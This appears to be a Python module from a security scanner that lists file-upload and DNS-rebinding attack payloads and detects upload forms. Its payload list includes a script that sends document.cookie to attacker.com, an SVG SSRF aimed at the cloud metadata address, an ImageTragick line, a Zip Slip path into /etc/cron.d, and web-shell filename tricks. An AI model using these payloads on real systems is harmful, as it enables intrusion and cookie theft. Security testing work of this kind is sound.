import re
from typing import Dict, List, Any


class FileUploadDNSExploits:
    """Advanced File Upload and DNS Rebinding exploits."""

    def generate_file_upload_payloads(self) -> List[Dict]:
        return [
            {'name': 'Double extension', 'payload': 'shell.php.jpg', 'severity': 'CRITICAL', 'type': 'file_upload'},
            {'name': 'Null byte', 'payload': 'shell.php%00.jpg', 'severity': 'CRITICAL', 'type': 'file_upload'},
            {'name': 'Content-Type bypass', 'payload': 'Upload .php with Content-Type: image/jpeg', 'severity': 'CRITICAL', 'type': 'file_upload'},
            {'name': 'SVG XSS', 'payload': '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', 'severity': 'HIGH', 'type': 'file_upload'},
            {'name': 'SVG SSRF', 'payload': '<svg xmlns="http://www.w3.org/2000/svg"><image href="http://169.254.169.254"/></svg>', 'severity': 'CRITICAL', 'type': 'file_upload'},
            {'name': 'HTML file upload', 'payload': '<script>fetch("https://attacker.com/steal?c="+document.cookie)</script>', 'severity': 'HIGH', 'type': 'file_upload'},
            {'name': 'Polyglot file', 'payload': 'File that is valid GIF + valid PHP', 'severity': 'CRITICAL', 'type': 'file_upload'},
            {'name': 'EXIF XSS', 'payload': 'Image with XSS in EXIF data (Camera, Comment fields)', 'severity': 'MEDIUM', 'type': 'file_upload'},
            {'name': 'Zip Slip', 'payload': 'Archive with ../../../etc/cron.d/shell entries', 'severity': 'CRITICAL', 'type': 'file_upload'},
            {'name': 'ImageMagick ImageTragick', 'payload': 'push graphic-context viewBox 0 0 1 1 fill "url(https://attacker.com)"', 'severity': 'CRITICAL', 'type': 'file_upload'},
            {'name': 'ffmpeg SSRF', 'payload': 'Video with external reference in HLS playlist', 'severity': 'HIGH', 'type': 'file_upload'},
            {'name': 'PDF JavaScript', 'payload': '/Type /Action /S /JavaScript /JS (app.alert("XSS"))', 'severity': 'HIGH', 'type': 'file_upload'},
            {'name': 'XXE in DOCX', 'payload': 'Word document with XXE in document.xml', 'severity': 'CRITICAL', 'type': 'file_upload'},
        ]

    def generate_dns_rebinding_payloads(self) -> List[Dict]:
        return [
            {'name': 'Basic rebinding', 'description': 'Domain switches DNS from attacker IP to internal IP', 'severity': 'HIGH', 'type': 'dns_rebinding'},
            {'name': 'TTL=0 rebinding', 'description': 'Set DNS TTL to 0 for immediate rebinding', 'severity': 'HIGH', 'type': 'dns_rebinding'},
            {'name': 'Multiple A records', 'description': 'Return both attacker and internal IPs', 'severity': 'HIGH', 'type': 'dns_rebinding'},
            {'name': 'DNS pinning', 'description': 'Pin DNS to bypass rebinding protection', 'severity': 'HIGH', 'type': 'dns_rebinding'},
        ]

    def detect_upload_indicators(self, body: str) -> List[Dict]:
        findings = []
        if 'type="file"' in body.lower():
            findings.append({'type': 'file_upload', 'severity': 'MEDIUM', 'detail': 'File upload form detected', 'confidence': 0.8})
        if 'enctype="multipart/form-data"' in body.lower():
            findings.append({'type': 'multipart_form', 'severity': 'MEDIUM', 'detail': 'Multipart form detected — test file upload', 'confidence': 0.7})
        if 'dropzone' in body.lower() or 'drag' in body.lower():
            findings.append({'type': 'drag_drop_upload', 'severity': 'MEDIUM', 'detail': 'Drag-and-drop upload detected', 'confidence': 0.6})
        return findings